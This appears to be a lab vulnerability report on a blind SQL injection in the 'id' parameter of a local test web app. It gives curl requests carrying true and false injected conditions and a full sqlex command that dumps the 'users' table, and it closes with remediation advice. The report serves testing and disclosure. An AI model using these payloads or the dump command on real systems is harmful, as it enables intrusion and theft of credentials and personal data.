# SQL Injection in `id` parameter (127.0.0.1:8000)

**Severity:** high  
**CVSS 3.1:** 9.8 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)  
**CWE:** CWE-89: Improper Neutralization of Special Elements used in an SQL Command  
**Confidence:** confirmed

## Summary

The `id` GET parameter of `http://127.0.0.1:8000/mysql/product?id=1` is vulnerable to boolean-based blind SQL injection. User input reaches the SQL query without parameterisation, allowing an unauthenticated attacker to read arbitrary data from the MySQL back-end.

## Steps to Reproduce

1. Send the request with a **true** condition injected:

```bash
curl -sS -k -i 'http://127.0.0.1:8000/mysql/product?id=1%20AND%2005258%3D5258'
```

2. Send the identical request with a **false** condition — one bit of the injected expression flipped, everything else unchanged:

```bash
curl -sS -k -i 'http://127.0.0.1:8000/mysql/product?id=1%20AND%201%3D2'
```

3. The two responses differ. Because the only difference between the requests is the truth value of an SQL expression, the expression is being evaluated by the database.

4. The injected expression is:

```sql
 AND 05258=5258
```

5. Observed evidence: true/false pair differentiated by Content Length, Page Ratio; 5 independent arithmetic conditions reproduced the split

## Reproduction with sqlex

```bash
sqlex -u 'http://127.0.0.1:8000/mysql/product?id=1' -t 'B' -b --flush-session --threads '8' --banner --current-user --current-db --hostname --dbs -D 'shop' --tables -T 'users' --columns --dump --output-json '/mnt/Data/0x00-{OnGoingJobs}/0x000 {Jobs}/0x01-{ Freelancing }/0x009 { hacking tools }/sqlex/lab-writeup/transcripts/LAB-01-findings.jsonl' --report '/mnt/Data/0x00-{OnGoingJobs}/0x000 {Jobs}/0x01-{ Freelancing }/0x009 { hacking tools }/sqlex/lab-writeup/transcripts/LAB-01-report.md'
```

## Impact

An attacker can enumerate and exfiltrate the contents of the database, including any credentials, session material, and personal data it holds. Depending on the privileges of the database account, this can be escalated to file read/write on the database host and, with stacked queries or `COPY ... TO PROGRAM` / `xp_cmdshell`, to remote code execution.

## Remediation

Use parameterised queries (prepared statements) for every query that incorporates user input. Where the untrusted value is an identifier rather than a literal, validate it against an allow-list. Escaping and WAF filtering are not sufficient mitigations. Additionally, run the application's database account with the least privilege required.
